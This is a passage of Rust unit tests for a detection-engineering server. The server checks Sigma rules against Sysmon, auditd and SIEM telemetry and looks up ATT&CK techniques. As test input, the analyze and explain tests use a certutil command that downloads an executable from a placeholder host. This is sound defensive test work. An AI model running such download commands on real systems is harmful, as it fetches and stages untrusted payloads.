                rules: rules.iter().map(|r| r.to_string()).collect(),
                process_creation_from_auditd: false,
                siem_scope: None,
                siem_field_map: None,
            }))
            .expect("valid input")
            .0
    }

    const SYSMON_EXCLUDES_RUNDLL: &str = "<Sysmon>\n<EventFiltering>\n<RuleGroup groupRelation=\"or\">\n\
        <ProcessCreate onmatch=\"exclude\">\n<Image condition=\"image\">certutil.exe</Image>\n\
        </ProcessCreate>\n</RuleGroup>\n</EventFiltering>\n</Sysmon>\n";

    #[test]
    fn feasibility_cites_the_excluding_line_and_carries_limits() {
        let out = feasibility(SensorArg::Sysmon, SYSMON_EXCLUDES_RUNDLL, &[IMAGE_KEYED]);
        assert_eq!(out.counts.dead, 1, "{out:?}");
        assert_eq!(out.rules[0].verdict, FeasibilityVerdictOut::Dead);
        assert!(
            out.rules[0].reasons[0].contains("sysmonconfig.xml:5"),
            "{:?}",
            out.rules[0].reasons
        );
        assert!(
            out.summary.starts_with("At least 1 of 1"),
            "{}",
            out.summary
        );
        assert!(out.limits.iter().any(|l| l.contains("floor")));
        assert!(
            !out.notes.is_empty(),
            "the Sysmon-only-source note is stated"
        );
    }

    #[test]
    fn feasibility_skips_another_platforms_rule_and_says_so() {
        let linux = "title: L\nid: l\nlogsource: { product: linux, service: auditd }\n\
                     detection:\n  sel:\n    type: EXECVE\n  condition: sel\n";
        let out = feasibility(
            SensorArg::Sysmon,
            SYSMON_EXCLUDES_RUNDLL,
            &[linux, "not: a rule"],
        );
        assert!(out.rules.is_empty());
        assert_eq!(out.skipped.len(), 2, "{:?}", out.skipped);
        assert!(out.skipped[0].contains("not windows"), "{:?}", out.skipped);
        assert!(
            out.summary.contains("nothing was checked"),
            "{}",
            out.summary
        );
    }

    #[test]
    fn feasibility_auditd_reads_an_unlogged_record_type_as_dead() {
        let rule = "title: Audio\nid: a\nlogsource: { product: linux, service: auditd }\n\
                    detection:\n  sel:\n    type: EXECVE\n    a0: arecord\n  condition: sel\n";
        let out = feasibility(SensorArg::Auditd, "-w /etc/passwd -p wa\n", &[rule]);
        assert_eq!(out.counts.dead, 1, "{out:?}");
        let out = feasibility(SensorArg::Auditd, "-a always,exit -S execve\n", &[rule]);
        assert_eq!(out.counts.live, 1, "{out:?}");
    }

    #[test]
    fn feasibility_refuses_a_bad_sysmon_config_rather_than_answering() {
        let err = server()
            .check_feasibility(Parameters(FeasibilityArgs {
                sensor: SensorArg::Sysmon,
                config: "<not xml".into(),
                rules: vec![IMAGE_KEYED.into()],
                process_creation_from_auditd: false,
                siem_scope: None,
                siem_field_map: None,
            }))
            .err()
            .expect("a malformed config is refused");
        assert!(err.message.contains("Sysmon config"), "{err:?}");
    }

    fn siem(config: &str, scope: Option<&str>) -> Result<FeasibilityOutput, ErrorData> {
        server()
            .check_feasibility(Parameters(FeasibilityArgs {
                sensor: SensorArg::Siem,
                config: config.into(),
                rules: vec![IMAGE_KEYED.into()],
                process_creation_from_auditd: false,
                siem_scope: scope.map(str::to_string),
                siem_field_map: None,
            }))
            .map(|j| j.0)
    }

    #[test]
    fn feasibility_against_a_siem_field_list_names_the_missing_field() {
        let out = siem("User\nHostname\n", Some("windows/process_creation")).expect("valid");
        assert_eq!(out.counts.dead, 1, "{out:?}");
        assert!(
            out.rules[0].reasons.iter().any(|r| r.contains("`Image`")),
            "{:?}",
            out.rules
        );
        assert!(out.limits.iter().any(|l| l.contains("--siem-field-map")));
        let out = siem(
            "process.executable\nprocess.command_line\n",
            Some("windows"),
        )
        .expect("valid");
        assert_eq!(out.counts.live, 1, "{out:?}");
    }

    #[test]
    fn feasibility_against_a_siem_needs_a_scope() {
        let err = siem("Image\n", None).expect_err("refused");
        assert!(err.message.contains("siem_scope"), "{err:?}");
        let err = siem("Image\n", Some("windows,linux")).expect_err("refused");
        assert!(err.message.contains("same product"), "{err:?}");
    }

    // --- tool behaviour -----------------------------------------------------

    #[test]
    fn analyze_resolves_a_known_action_with_its_telemetry() {
        let out = analyze(
            "certutil -urlcache -f http://x/a.exe a.exe",
            PlatformArg::Windows,
        );
        let f = out
            .findings
            .first()
            .expect("certutil is modeled on windows");
        assert!(f.techniques.iter().any(|t| t.id == "T1105"));
        assert!(!f.telemetry.is_empty());
        assert_eq!(f.detectability_band, "HIGH");
        assert_eq!(out.platform, "windows-sysmon");
        assert!(!out.knowledge_base_note.is_empty());
    }

    #[test]
    fn a_bare_technique_id_matches_its_sub_techniques() {
        let s = server();
        let sub = s
            .lookup_technique(Parameters(LookupArgs {
                technique_id: "T1059.001".into(),
                platform: Some(PlatformArg::Windows),
            }))
            .expect("a well-formed id")
            .0;
        let parent = s
            .lookup_technique(Parameters(LookupArgs {
                technique_id: "T1059".into(),
                platform: Some(PlatformArg::Windows),
            }))
            .expect("a well-formed id")
            .0;
        let n = |o: &LookupOutput| o.platforms.iter().map(|p| p.actions.len()).sum::<usize>();
        assert!(n(&sub) > 0, "T1059.001 is modeled on windows");
        assert!(
            n(&parent) >= n(&sub),
            "the parent id subsumes its sub-techniques"
        );
    }

    #[test]
    fn a_technique_id_is_not_matched_by_prefix_alone() {
        // The dot guard: a match is the id exactly, or the id followed by `.`
        // and a sub-technique. Without it, `T1059` would sweep in anything
        // merely starting with those characters and silently over-report.
        // Asserted as a property over whatever the bases contain, so it stays
        // true as coverage grows.
        let s = server();
        for id in ["T1059", "T1053", "T1105"] {
            let out = s
                .lookup_technique(Parameters(LookupArgs {
                    technique_id: id.into(),
                    platform: None,
                }))
                .expect("a well-formed id")
                .0;
            for p in &out.platforms {
                for a in &p.actions {
                    let base = s.base(match p.platform.as_str() {
                        "linux-auditd" => PlatformArg::Linux,
                        "windows-sysmon" => PlatformArg::Windows,
                        _ => PlatformArg::Macos,
                    });
                    let entry = base
                        .entries
                        .iter()
                        .find(|e| e.id == a.action)
                        .expect("the action came from this base");
                    assert!(
                        entry
                            .techniques
                            .iter()
                            .any(|t| t.id == id || t.id.starts_with(&format!("{id}."))),
                        "{} was returned for {id} without carrying it",
                        a.action
                    );
                }
            }
        }
    }

    #[test]
    fn a_malformed_technique_id_is_rejected_rather_than_reported_as_unmodeled() {
        // The reason this matters is not input hygiene. Every empty result in
        // this crate means "not modeled", and describe_coverage exists to make
        // that checkable. If a typo also produced an absence, a caller could
        // not tell its own mistake from a real coverage gap — and the guarantee
        // that absence means something specific would be false.
        let s = server();
        for bad in [
            "",
            "T105",
            "T10O5",
            "attack.t1059",
            "T1059.1",
            "1059",
            "TT1059",
        ] {
            let result = s.lookup_technique(Parameters(LookupArgs {
                technique_id: bad.into(),
                platform: None,
            }));
            match result {
                Err(e) => assert!(
                    e.message.contains("not an ATT&CK technique id"),
                    "{bad}: {}",
                    e.message
                ),
                Ok(_) => panic!("`{bad}` was answered as though it were a technique id"),
            }
        }
    }

    #[test]
    fn well_formed_technique_ids_are_accepted() {
        for good in ["T1059", "T1059.001", "t1105", "  T1053.005  "] {
            assert!(
                server()
                    .lookup_technique(Parameters(LookupArgs {
                        technique_id: good.into(),
                        platform: None,
                    }))
                    .is_ok(),
                "{good} is a valid technique id"
            );
        }
    }

    #[test]
    fn an_unmodeled_technique_reports_a_gap_not_a_clean_bill() {
        let out = server()
            .lookup_technique(Parameters(LookupArgs {
                technique_id: "T9999".into(),
                platform: None,
            }))
            .expect("a well-formed id")
            .0;
        assert!(out.summary.contains("NOT a finding"));
        assert!(out.platforms.iter().all(|p| p.actions.is_empty()));
    }

    #[test]
    fn technique_lookup_is_case_insensitive_and_trimmed() {
        let out = server()
            .lookup_technique(Parameters(LookupArgs {
                technique_id: "  t1105  ".into(),
                platform: Some(PlatformArg::Windows),
            }))
            .expect("a well-formed id")
            .0;
        assert_eq!(out.technique_id, "T1105");
        assert!(!out.platforms[0].actions.is_empty());
    }

    #[test]
    fn a_revoked_id_is_answered_for_its_replacement_and_says_so() {
        // T1070.002 was reissued as T1685.006 in ATT&CK v19. Answering it as
        // "not modeled" would be a false absence.
        let out = server()
            .lookup_technique(Parameters(LookupArgs {
                technique_id: "T1070.002".into(),
                platform: Some(PlatformArg::Linux),
            }))
            .expect("a well-formed id")
            .0;
        assert_eq!(out.technique_id, "T1070.002");
        assert!(!out.platforms[0].actions.is_empty());
        assert!(out.limits.iter().any(|l| l.contains("T1685.006")));
    }

    #[test]
    fn coverage_reports_every_platform_with_its_own_note() {
        let out = server()
            .describe_coverage(Parameters(CoverageArgs { platform: None }))
            .0;
        assert_eq!(out.platforms.len(), 3);
        for p in &out.platforms {
            assert!(p.modeled_actions > 0, "{} models actions", p.platform);
            assert!(!p.techniques.is_empty());
            assert!(!p.note.is_empty(), "{} carries its caveat", p.platform);
            assert!(
                p.techniques.windows(2).all(|w| w[0] <= w[1]),
                "techniques are sorted, so the list is diffable"
            );
        }
    }

    fn explain(rule: &str, benign: &[&str]) -> ExplainOutput {
        server()
            .explain_sigma_rule(Parameters(ExplainArgs {
                rule: rule.into(),
                platform: None,
                benign_commands: benign.iter().map(|s| s.to_string()).collect(),
            }))
            .expect("rule explains")
            .0
    }

    #[test]
    fn explain_gives_a_confirmed_example_and_measures_your_corpus() {
        let out = explain(IMAGE_KEYED, &["certutil -urlcache -f http://x/a a", "dir"]);
        assert_eq!(out.platform, "windows-sysmon", "taken from the rule");
        assert_eq!(out.shapes.len(), 1);
        assert!(out.shapes[0].decidable_from_command_line);
        assert!(out.shapes[0].example.is_some());
        let yours = out.your_commands.expect("given");
        assert_eq!(yours.fires.len(), 1);
        assert_eq!(yours.fires[0].source, "input:1");
        assert!(out.limits.iter().any(|l| l.contains("smoke test")));
    }

    #[test]
    fn explain_names_the_host_field_a_shape_needs() {
        let out = explain(PARENT_KEYED, &[]);
        assert_eq!(out.shapes[0].host_fields, vec!["ParentImage"]);
        assert!(!out.shapes[0].decidable_from_command_line);
        assert_eq!(out.shapes[0].example, None);
    }

    #[test]
    fn a_rule_that_is_not_sigma_is_a_parameter_error_not_a_verdict() {
        // Returning some default verdict for unparseable input would be the
        // worst possible failure here: a confident answer from nothing.
        let result = server().evaluate_sigma_rule(Parameters(EvaluateArgs {
            rule: "this is not a sigma rule".into(),
            command: "whoami".into(),
            platform: PlatformArg::Windows,
        }));
        // `Json<T>` is not Debug, so match rather than expect_err.
        match result {
            Err(e) => assert!(e.message.contains("Sigma rule"), "message: {}", e.message),
            Ok(_) => panic!("unparseable input produced a verdict"),
        }
    }

    #[test]
    fn the_server_instructions_state_the_contract() {
        // The instructions reach the client before any tool is called, and are
        // the only place the contract is delivered unprompted.
        let s = server();
        let info = ServerHandler::get_info(&s);
        let text = info.instructions.expect("instructions are set");
        assert!(text.contains("`indeterminate` is not `no`"));
        assert!(text.contains("describe_coverage"));
        assert!(
            text.contains("does \nnot provide evasion guidance") || text.contains("evasion"),
            "scope statement survives"
        );
    }
}
